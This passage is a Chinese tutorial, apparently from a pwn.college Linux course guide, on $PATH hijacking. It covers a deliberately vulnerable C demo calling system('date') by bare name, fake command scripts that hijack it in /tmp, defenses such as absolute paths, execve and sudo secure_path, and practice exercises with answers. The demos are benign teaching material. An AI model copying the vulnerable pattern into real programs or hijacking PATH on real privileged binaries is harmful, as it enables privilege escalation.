为什么很多真实的 Linux C/C++ 程序（如带 SUID 位的工具或嵌入式设备里的管理程序）会中招？下面我们在你自己的 Linux 机器上用 9 行标准 C 代码写一个微型演示程序（完全在普通用户权限的 `/tmp/path_lab` 下安全运行，不涉及任何系统修改），亲眼看看 C 语言库函数 `system()` 是如何被 `$PATH` 劫持的：

```bash
# 1. 在 /tmp 下创建隔离的实验目录
mkdir -p /tmp/path_lab/mybin && cd /tmp/path_lab

# 2. 编写一个存在 PATH 劫持隐患的微型 C 程序 vuln_demo.c
cat << 'EOF' > vuln_demo.c
#include <stdio.h>
#include <stdlib.h>

int main(void) {
    // 危险写法：调用 system() 时使用了裸命令名 "date"，而非绝对路径 "/bin/date"
    // system() 底层会启动 /bin/sh -c "date"，而 /bin/sh 会信任调用者传入的 $PATH！
    puts("[*] 正在查询系统时间...");
    int ret = system("date");
    return ret;
}
EOF

# 3. 用 gcc 编译生成可执行文件 vuln_demo
gcc vuln_demo.c -o vuln_demo

# 4. 正常执行：输出真实的系统日期时间
./vuln_demo

# 5. 构造一个冒牌的 date 脚本并赋予执行权限
cat << 'EOF' > /tmp/path_lab/mybin/date
#!/bin/bash
echo "[!] 警告：date 命令已被 PATH 劫持！当前执行的脚本是: $0"
EOF
chmod +x /tmp/path_lab/mybin/date

# 6. 通过前置自定义目录到 PATH 劫持 vuln_demo 的执行流
PATH="/tmp/path_lab/mybin:$PATH" ./vuln_demo

# 7. 实验完毕，清理临时目录保持环境整洁
cd /tmp && rm -rf /tmp/path_lab
```

真实终端输出：

```text
[*] 正在查询系统时间...
Sat Dec  5 03:02:32 AM PST 2026
[*] 正在查询系统时间...
[!] 警告：date 命令已被 PATH 劫持！当前执行的脚本是: /tmp/path_lab/mybin/date
```

看到没有？你一行 C 代码都没改、也没有覆盖系统里的 `/bin/date`，仅仅是把 `/tmp/path_lab/mybin` 塞到了环境变量 `PATH` 的最前面，就彻底改写了编译好的二进制程序 `vuln_demo` 的运行行为！

### 6.4 攻防一体：开发者如何根治 PATH 劫持漏洞？

知道了怎么攻，更要知道怎么防。在生产代码与安全审计中，根治 PATH 劫持主要有三道防线：
1. **代码中永远硬编码绝对路径**：把 `system("rm -f /tmp/a")` 改为 `/bin/rm`，更好的是彻底抛弃会拉起 Shell 的 `system()`，改用不经过 Shell 且直接指定绝对路径的系统调用 **`execve("/bin/rm", argv, envp)`** 或 **`execv("/bin/rm", argv)`**（注意：名字里带 **`p`** 的 `execvp()` / `execlp()` 会搜索 `PATH`，而不带 `p` 的 `execv()` / `execve()` 不会搜索 `PATH`！）。
2. **高权限程序主动清洗环境变量**：例如我们在 [模块 10](./13-dojo-untangling-users.md) 学过的 `sudo`，它在 `/etc/sudoers` 里默认开启了 `Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"`——不管普通用户在运行 `sudo` 前把 `PATH` 改得多花哨，`sudo` 都会在提权前强行把 `PATH` 重置为这份受信白名单。
3. **脚本开头显式固定安全 `PATH`**：编写由 `root` 或 `cron` 定时任务运行的运维脚本时，在 `#!/bin/bash` 之后立刻写死一行 `export PATH="/usr/sbin:/usr/bin:/sbin:/bin"`。

> [!TIP]
> **逆向视角衔接（用 IDA / Ghidra 审计二进制时一眼识别 CWE-426）**：等你后续开始用 **Ghidra** 或 **IDA Pro** 反编译真实的 Linux ELF 程序（特别是带有 SUID 位的 CTF 提权题、路由器固件 CGI 程序或企业内部运维工具）时，只要你在反编译出的 C 伪代码里看到类似下面的片段：
> - `system("tar -xzf backup.tar.gz");`
> - `popen("ps -ef", "r");`
> - `execvp("ls", argv);`
>
> 请立刻检查两个问题：**第一，字符串参数里是不是没有以 `/` 开头的绝对路径？第二，程序本身有没有主动重置 `PATH` 环境变量？** 如果答案是“无绝对路径 + 未清洗 `PATH`”，恭喜你——你已经靠今天这一课的功底，在反编译结果里亲手挖出了一个经典的 **CWE-426（不受信任的搜索路径 / Untrusted Search Path）** 高危提权漏洞！

---

> [!WARNING]
> **PATH 实操四大避坑清单（新手最容易栽跟头的细节）**：
> 1. **在假命令脚本里递归调用自己（Fork 炸弹警告！）**：如果你写了一个假 `rm` 脚本，想在偷看完 `/flag` 后再顺手帮原程序执行真正的删除操作，**千万不要**在脚本里裸写 `rm "$@"`——因为你的目录排在 `$PATH` 第一位，这会导致假 `rm` 无限循环调用自己，瞬间卡死整个容器！如需调用原版命令，**必须写绝对路径** `/bin/rm "$@"`。
> 2. **忘记 `chmod +x` 或漏写 `#!/bin/bash`**：新建的脚本没有执行权限时，`$PATH` 查找会直接跳过它，导致依然命中后面的系统真命令；漏写 Shebang 在面对 C 语言 `execvp()` 调用时会直接报 `Exec format error`。
> 3. **警惕 `$PATH` 中的 `.`（当前目录）与“多余的空冒号”**：绝对不要为了图省事把 `.` 写进个人或 `root` 的 `PATH`（如 `PATH=.:$PATH`），更要警惕拼接时出现**前导冒号、尾随冒号或双冒号**（例如当 `$MY_DIR` 恰好未定义为空时，`PATH="$MY_DIR:$PATH"` 会展开成 **`":/usr/bin:/bin"`**）。按 POSIX 规范，`$PATH` 里的空段等价于当前目录 `.`！一旦你 `cd` 进一个陌生目录（比如 `/tmp`）并随手敲了 `ls`，攻击者提前藏在 `/tmp/ls` 里的木马就会被瞬间触发！
> 4. **别把“把路径加在后面”和“加在前面”混为一谈**：新增不存在的命令，放前面或放后面都可以；**劫持已存在的命令，必须放在最前面**（`PATH="/你的目录:$PATH"`），并在执行高危目标前先用 `which -a <命令名>` 肉眼复核第一行确实是自己的脚本。

---

## 课后动手小练习

纸上得来终觉浅，下面 3 道练习分别对应“排错判断”、“安全沙箱实战”和“逆向脚本热身”，建议全部亲手思考并敲一遍。

### 练习 1：火眼金睛——诊断 4 个经典的 `PATH` 踩坑现场

请仔细阅读以下 4 个常见场景，分别指出哪里出了问题以及该如何修正：

1. 小明想把新工具目录 `/opt/mytools` 加到 `PATH`，敲了 `export PATH=/opt/mytools`，结果一敲 `ls` 和 `vim` 全都报 `command not found`。
2. 小红做第 5 关“Hijacking Commands”时，写好了 `/home/hacker/mybin/rm` 并给了 `+x` 权限，随后运行 `PATH="$PATH:/home/hacker/mybin" /challenge/run`，结果不仅没拿到 flag，`/flag` 还被删掉了。
3. 小刚想查看 `cd` 命令藏在硬盘哪个目录下，于是敲了 `which cd`，终端什么也没输出，他怀疑自己系统里的 `cd` 被删了。
4. 某位运维同学在脚本里写了一句 `export PATH="$EXTRA_BIN:$PATH"`，但忘了提前给变量 `EXTRA_BIN` 赋值（即它为空），请问这会悄悄埋下什么安全隐患？

<details>
<summary>点击查看参考答案与解析</summary>

1. **直接覆盖丢失了原有系统目录**：`export PATH=/opt/mytools` 把原先的 `/usr/bin`、`/bin` 等全部抹掉了。
   - **修正**：使用冒号拼接保留旧值——`export PATH="/opt/mytools:$PATH"`（或先恢复默认系统 `PATH` 再拼接）。
2. **自定义目录放错了顺序（尾部追加无法劫持已存在的命令）**：`$PATH` 从左到右搜索，把 `/home/hacker/mybin` 放在末尾时，Shell 会先在 `/usr/bin/rm` 命中真正的系统 `rm` 并立刻执行，根本轮不到后面的假 `rm`。
   - **修正**：把自定义目录**置顶**——`PATH="/home/hacker/mybin:$PATH" /challenge/run`，并且执行前先用 `PATH="/home/hacker/mybin:$PATH" which -a rm` 确认第一行是自己的脚本。
3. **`cd` 是 Shell 内建命令，不是磁盘上的外部程序**：`which` 只搜索 `$PATH` 目录里的外部可执行文件，因此查不到内建命令 `cd`。
   - **修正**：使用 Bash 内建的 `type -a cd`（会输出 `cd is a shell builtin`）或 `command -v cd`。
4. **前导空冒号等价于把当前工作目录 `.` 放到了 `$PATH` 第一位（高危安全隐患）**：当 `$EXTRA_BIN` 为空时，展开结果变成 `PATH=":/usr/local/bin:/usr/bin:..."`。按照 POSIX 规范，开头的空段等同于 `.`（当前工作目录）。只要该用户进入任何其他人可写的目录（如 `/tmp`）并执行任意裸命令，该目录下的同名恶意文件就会被优先执行！
   - **修正**：拼接前先判断变量非空，例如 `[ -n "$EXTRA_BIN" ] && export PATH="$EXTRA_BIN:$PATH"`。

</details>

### 练习 2：本地安全沙箱——亲手演练 `PATH=""` 阻断与同名命令劫持

在你的本地 Linux 终端的 `/tmp/path_practice` 目录下，不用联网就能完整模拟 pwn.college 第 1 关和第 5 关的机制：

1. 在 `/tmp/path_practice` 下创建一个模拟靶场脚本 `sim_run.sh`，内容为调用裸命令 `whoami` 打印当前身份，并赋予可执行权限。
2. 用单条命令临时覆盖 `PATH=""` 运行 `./sim_run.sh`，观察无法找到 `whoami` 时的报错效果，并验证退出后你当前终端的 `whoami` 依然正常。
3. 在 `/tmp/path_practice/fakebin` 下创建一个冒牌 `whoami` 脚本，使其输出 `root (hijacked!)`，并用 `PATH=...:$PATH` 成功劫持 `./sim_run.sh` 的输出。
4. 用 `which -a whoami` 验证劫持优先级，实验完成后删除 `/tmp/path_practice`。

<details>
<summary>点击查看参考答案与解析</summary>

完整可运行的 Bash 实验步骤如下：

```bash
# 1. 创建实验目录与模拟目标脚本 sim_run.sh
mkdir -p /tmp/path_practice/fakebin && cd /tmp/path_practice

cat << 'EOF' > sim_run.sh
#!/bin/bash
echo "[*] 模拟程序即将调用裸命令 whoami："
whoami
EOF
chmod +x sim_run.sh

# 先看正常输出
./sim_run.sh

# 2. 模拟第 1 关：仅针对单条命令清空 PATH 阻断 whoami 查找
PATH="" ./sim_run.sh

# 验证当前 Shell 的 PATH 完好无损
whoami

# 3. 模拟第 5 关：编写冒牌 whoami 并赋予执行权限
cat << 'EOF' > /tmp/path_practice/fakebin/whoami
#!/bin/bash
echo "root (hijacked!)"
EOF
chmod +x /tmp/path_practice/fakebin/whoami

# 4. 用 which -a 验证冒牌命令已成功置顶，再触发劫持
PATH="/tmp/path_practice/fakebin:$PATH" which -a whoami
PATH="/tmp/path_practice/fakebin:$PATH" ./sim_run.sh

# 5. 清理临时目录
cd /tmp && rm -rf /tmp/path_practice
```

**典型终端输出**：

```text
[*] 模拟程序即将调用裸命令 whoami：
hacker
[*] 模拟程序即将调用裸命令 whoami：
./sim_run.sh: line 3: whoami: No such file or directory
hacker
/tmp/path_practice/fakebin/whoami
/usr/bin/whoami
/bin/whoami
[*] 模拟程序即将调用裸命令 whoami：
root (hijacked!)
```

</details>

### 练习 3：逆向与脚本热身——用 Python 从零手写一个 `my_which.py`

理解一个系统机制的最好办法，就是亲手用代码把它复现出来。请编写一个 Python 3 脚本 `my_which.py`，要求：

1. 从命令行参数接收一个目标裸命令名（如 `python3 my_which.py cat`）。
2. 通过 `os.environ.get("PATH", "")` 读取当前进程的 `PATH` 环境变量并按冒号 `:` 拆分（注意遵循 POSIX 规范：空项视为当前目录 `.`）。
3. 从左到右遍历每个目录，检查拼接后的候选路径是否**同时满足**：是一个普通文件（`os.path.isfile`）且具备可执行权限（`os.access(..., os.X_OK)`）。
4. 按优先级顺序打印出所有命中的路径，并明确标出第 1 个会被 Shell 实际执行的路径。

<details>
<summary>点击查看参考答案与解析</summary>

完整可运行的 Python 3 脚本（保存为 `/tmp/my_which.py` 测试，用完可删除）：

```python
#!/usr/bin/env python3
"""手动复现 Linux `which -a` 的 PATH 环境变量查找逻辑"""
import os
import sys


def find_in_path(cmd: str) -> list[str]:
    # 1. 从当前进程环境中读取 PATH，按冒号拆分为有序目录列表
    path_env = os.environ.get("PATH", "")
    directories = path_env.split(":")

    matches = []
    # 2. 严格按照从左到右的顺序逐个目录检查
    for directory in directories:
        # POSIX 规范：PATH 中的空项等价于当前工作目录 "."
        search_dir = directory if directory else "."
        candidate = os.path.join(search_dir, cmd)

        # 3. 必须同时满足：是普通文件（非目录）且拥有可执行权限 (X_OK)
        if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
            matches.append(candidate)

    return matches


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(f"用法: python3 {sys.argv[0]} <命令名>")
        sys.exit(1)

    target = sys.argv[1]
    results = find_in_path(target)
    if results:
        for idx, path in enumerate(results, start=1):
            tag = " <-- Shell 实际执行的第一个匹配项" if idx == 1 else ""
            print(f"[{idx}] {path}{tag}")
    else:
        print(f"在 PATH 中未找到可执行命令: {target}")
```

运行测试：

```bash
# 1. 查询系统自带命令 cat
python3 /tmp/my_which.py cat

# 2. 对比系统原版 which -a 的输出
which -a cat

# 3. 清理临时脚本
rm -f /tmp/my_which.py
```

**典型终端输出**：

```text
[1] /usr/bin/cat <-- Shell 实际执行的第一个匹配项
[2] /bin/cat
/usr/bin/cat
/bin/cat
```

通过这短短 30 行 Python，你把 Shell 查找命令、权限过滤（`X_OK`）、从左到右优先级以及 POSIX 空路径段规则一次性全部具象化了——以后无论是排查环境问题，还是在逆向分析中审计 `PATH` 劫持漏洞，你脑海里都会清晰浮现出这套底层查找逻辑！

</details>

<!-- NEXT_STEP_NAV_START -->
---

> ⬅️ 上一课：[Terminal Multiplexing（终端复用：`screen` 与 `tmu…](./16-dojo-terminal-multiplexing.md) ｜ 📖 [本课目录](./README.md) ｜ ➡️ 下一课：[Silly Shenanigans（Linux 多用户配置陷阱与安全机制演练）](./18-dojo-silly-shenanigans.md)
